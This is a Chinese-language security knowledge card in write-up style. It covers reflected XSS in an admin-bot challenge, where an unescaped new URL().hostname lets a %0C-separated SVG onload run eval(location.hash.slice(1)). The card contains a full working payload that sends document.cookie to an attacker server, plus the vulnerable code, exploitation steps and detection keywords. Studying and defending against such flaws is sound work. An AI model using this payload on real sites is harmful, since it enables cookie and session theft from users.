---
id: web-generic-xss-hostname-reflection-formfeed-svg-hash-eval
title: 管理员 Bot 场景的 hostname 反射 XSS：校验分支未转义 new URL().hostname，%0C 合成 SVG onload + location.hash.slice(1) eval 外带 cookie
type: scenario
domain: web
path: web/generic/xss
technique: hostname-reflection-formfeed-hash-eval-xss
aliases:
- hostname 反射 XSS
- new URL().hostname 未转义
- '%0C 绕过 hostname 空格限制'
- location.hash.slice(1) eval
- SVG onload XSS
- Puppeteer 管理员 Bot XSS
tags:
- xss
- nodejs
- puppeteer
- admin-bot
- url-parser
- hostname
- formfeed
- location-hash
- cookie
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V822
  verified_at: '2026-11-15T16:01:50+08:00'
  notes: 已对照原文与 17 张图核对：Puppeteer Bot 源码（flag cookie httpOnly:false/samesite strict、parsedURL.hostname!==req.hostname 分支）与原文一致；第二个 escape() 位于模板字符串内为字面文本、<h1>test</h1> 原样回显、%0C 合成 SVG onload、location.hash.slice(1) eval 外带 cookie 的链路与 payload 均与原文一致；无版本信息未填 affected_versions
---

## 一句话结论

管理员 Bot（Puppeteer）场景下，服务端把用户 URL 交给 `new URL()` 解析后，在 hostname 校验失败分支里把 `parsedURL.hostname` 原样插入 HTML 响应（看似调用了 escape，实际只是字符串字面量）；攻击者提交 `https://<svg%0Conload=eval(location.hash.slice(1))>/#<JS>`，让 hostname 携带 `<svg ...>`（`%0C` 百分号编码换页符，绕过 hostname 不允许空格、解析后成为 HTML 空白的限制），页面渲染时 `onload` 执行 `location.hash.slice(1)` 取回的 JS，从而在挑战域内读取非 httpOnly 的 flag cookie 并外带到攻击者服务器。

## 原理

- **未转义的 hostname 反射**：代码为
  `res.send(\`Please provide a URL with a hostname of: ${escape(req.hostname)}, your parsed hostname was: escape(${parsedURL.hostname})\`)`。
  第二个 `escape(...)` 写在模板字符串内部，是普通文本而不是函数调用，因此 `parsedURL.hostname` 被直接插入 HTML 响应；此外 `new URL('https://<h1>test</h1>/')` 会把 `<h1>test</h1>` 作为 hostname 保留（原文实测回显 `<h1>test</h1>`），构成反射型 XSS 注入点。
- **hostname 字符限制**：URL 的 hostname 不能包含空格，`? # @ / \` 会破坏 hostname 结构，大小写还会被归一化，因此常见的 `<svg onload=...>`、带引号的 JS 无法直接放入 hostname。
- **%0C 当空白**：把 `%0C`（换页符 U+000C）百分号编码后放进 hostname，URL 解析器解码为 U+000C；HTML 解析在标签/属性边界处把 U+000C 当作空白，于是 `<svg%0Conload=eval(...)>` 被浏览器解析成 `<svg onload=eval(...)>`，绕过了“hostname 不能有空格”的限制。
- **hash 携带 JS**：`#` 之后是 fragment，不受 hostname 字符集限制；属性值 `eval(location.hash.slice(1))` 不需要空格、引号和分号，`onload` 触发时执行 `location.hash.slice(1)` 返回的任意 JS（如 `window.location='https://attacker/?cookie='+document.cookie`）。
- **为何能拿 flag**：Bot 先为挑战域名设置 `flag` cookie（`httpOnly: false`），再用同一域名打开攻击者控制的外层 URL；XSS 在挑战域执行，`document.cookie` 可读，`SameSite=strict` 对同源 XSS 无约束，cookie 被拼到攻击者 URL 外带。
- **外层 URL 结构**：攻击者让 Bot 访问 `https://challenge/visit?url=https://<svg%0Conload=eval(location.hash.slice(1))>/#window.location='https://attacker/?cookie='+document.cookie`。服务端 `url` 参数解析出的 hostname 即注入内容并反射到响应页；响应页自身地址的 fragment（外层 URL 的 `#...`）就是待执行 JS。

## 触发条件

- 存在管理员/审核 Bot（Puppeteer/Playwright）会访问用户提交的 URL，且访问目标为应用自身域名（cookie 生效域）。
- 应用在 URL 校验失败分支把 `new URL()` 解析出的 hostname（或其它 URL 组件）未转义插入 HTML 响应。
- flag/敏感数据放在非 httpOnly cookie 中（或页面内其它同源可读位置）。
- 浏览器把 `%0C` 解码后的换页符当 HTML 空白处理；HTML 属性值可无引号书写。

## 利用步骤

1. 阅读 Bot 源码：确认 cookie 域名、httpOnly/SameSite、`page.goto` 的目标、URL 校验逻辑与错误页拼接方式。
2. 确认反射点：提交 `url=https://<h1>test</h1>/`，观察响应中 hostname 被原样渲染为 HTML（而非转义文本）。
3. 构造 hostname XSS：用 `%0C` 代替空格，写成 `<svg%0Conload=eval(location.hash.slice(1))>`；URL 形如 `https://<svg%0Conload=eval(location.hash.slice(1))>/`。
4. 把外带 JS 放进外层 URL 的 fragment：`#window.location='https://<your-vps>/?cookie='+document.cookie`。
5. 提交完整外层 URL 给 Bot（`/visit?url=<上述 URL>`）；Bot 打开后响应页渲染 SVG，`onload` 执行 hash 中的 JS，把 `document.cookie` 发到 VPS。
6. 在 VPS 日志中取出 flag cookie。

## PoC

漏洞代码关键点：

```js
if (parsedURL.hostname !== req.hostname) {
    res.send(`Please provide a URL with a hostname of: ${escape(req.hostname)}, your parsed hostname was: escape(${parsedURL.hostname})`)
    return
}
```

（第二个 `escape(...)` 在模板字符串内，未真正调用，hostname 原样进入 HTML。）

原文最终 payload：

```text
https://<challenge-host>/visit?url=https://<svg%0Conload=eval(location.hash.slice(1))>/#window.location='https://<your-vps>/?cookie='+document.cookie
```

等价的注入内容解析示意：

```text
url=https://<svg%0Conload=eval(location.hash.slice(1))>/
# URL.hostname 解析为 "<svg\x0Conload=eval(location.hash.slice(1))>"
# 响应 HTML 中渲染为 <svg onload=eval(location.hash.slice(1))>
# 外层地址 fragment = window.location='https://<your-vps>/?cookie='+document.cookie
```

成功标志：Bot 访问后，VPS 收到含 `flag=...` 的请求；原文据此取得 flag。

## 变体与关联

- 变体（空白替换）：除 `%0C` 外，也可尝试 `%09`（Tab）、`%0A`（LF）等解析后成为 HTML 空白的控制字符，具体取决于 URL 解析器是否保留/删除它们以及浏览器归一化行为。
- 变体（JS 载体）：若不使用 hash，可尝试其它不在 hostname 字符集内的位置（路径、查询串）承载 JS，但需保持与服务端反射点一致；hash + `slice` 的优势是 hostname 内无需空格与引号。
- 变体（反射组件）：同一缺陷也常见于把 `parsedURL.origin`、`pathname`、错误消息等 URL 组件拼进 HTML 的错误页。
- 关联：[[web-generic-xss-path-segment-reflected-svg]]（路径段反射 + SVG onload 的同族，本卡是 hostname 反射与 %0C 空白绕过）；[[web-generic-xss-eval-location-pathname-nginx-percent2f-js-syntax]]（eval 位置组件执行 JS 的另一入口）；[[web-generic-xss-eval-blacklist-length-filter-bypass]]（location.hash 承载 payload 的同类思路）。
- 边界：响应做了真实 HTML 转义、或 hostname 被严格白名单校验、或 cookie 为 httpOnly 时本链失效；Bot 若不访问攻击者提供的外层 URL 也不成立。

## 检测与防御

- 防御：所有插入 HTML 的 URL 组件必须真正转义（对 `parsedURL.hostname` 调用 `escape-html` 等），不要依赖模板字符串里的“看起来像调用”的文本；对 hostname 做白名单校验（只允许应用自身域名）。
- 加固：敏感 cookie 设置 `httpOnly` 与合适 SameSite；Bot 访问用户 URL 前限制目标域；避免在错误页回显完整用户 URL。
- 检测：请求参数中出现 `<`、`>`、`%0C`、`%0D`、`%0A` 与 `svg`、`onload`、`eval`、`location.hash` 组合；Bot 访问日志出现请求参数含 HTML 标签的外层 URL；响应页 HTML 中出现未转义的 `<svg`/`<h1`。
